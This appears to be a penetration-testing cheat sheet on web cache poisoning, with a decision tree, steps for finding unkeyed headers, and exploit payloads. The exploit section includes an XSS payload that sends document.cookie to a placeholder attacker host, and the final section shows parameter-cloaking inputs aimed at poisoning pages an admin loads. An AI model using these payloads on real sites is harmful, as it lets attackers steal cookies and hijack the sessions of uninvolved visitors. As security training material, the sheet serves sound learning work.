# Web Cache Poisoning

[← Back to index](../README.md) · Stage 1 (non-interactive foothold)

Find an input the cache ignores (unkeyed) but the page reflects, and you poison one cached response that every later visitor — including the admin — receives. Use **Param Miner**.

> **The one rule:** The payload *and* the cache key must land on the same response. Confirm your input is unkeyed (doesn't change the cache key) and reflected, then poison — if it's keyed, only you get the payload.

## Decision tree

```mermaid
flowchart TD
  A["Is the response cacheable?"] --> B["Add unkeyed-header candidates (Param Miner)"]
  B --> C{"Input reflects but doesn't change the cache key?"}
  C -->|yes| D["Make it reflect something harmful"]
  C -->|no| K["Keyed — try cloaking / fat GET"]
  D --> E{"Payload type?"}
  E -->|script URL / HTML| XSS["Reflected XSS from cache"]
  E -->|redirect| RED["Redirect victims to exploit"]
  XSS --> WIN["Victim served the payload"]
  RED --> WIN
  K --> C
```

## 1. Keyed vs unkeyed

The **cache key** (usually path + query, sometimes Host) decides which requests share a response. An **unkeyed** input isn't part of the key, so your value is stored and served to requests that don't include it. Confirm caching via `X-Cache: hit/miss`, `Age`, `Cache-Control`.

## 2. Find the unkeyed input

```http
# Param Miner -> "Guess headers"
X-Forwarded-Host: EXPLOIT
X-Host: EXPLOIT
X-Forwarded-Scheme: nothttps        # can force a redirect
# confirm it reflects AND a clean request (no header) now gets your value
```

## 3. Exploit

```http
# reflected into a resource URL / HTML -> XSS from cache
X-Forwarded-Host: a."><script>fetch('https://EXPLOIT/?c='+document.cookie)</script>
# reflected into an imported script host -> point it at your server
X-Forwarded-Host: EXPLOIT
```

## 4. Advanced key manipulation

```text
# parameter cloaking — hide an excluded param after a delimiter the cache/app parse differently
?utm_content=x&excluded_param=y;utm_content=evil
# fat GET / duplicate param the cache ignores but the app honours
?param=legit&param=evil
```

## Troubleshooting

- **Payload vanishes** → the input is keyed; find a truly unkeyed one with Param Miner.
- **Reflects but won't cache** → cache-bust your probe but confirm the real URL gets poisoned.
- **Cache busts too fast** → re-poison right before testing; note `Age`.
- **Need the admin specifically** → poison the exact path the admin loads.
- **Keyed query** → parameter cloaking or fat-GET to smuggle an unkeyed value.
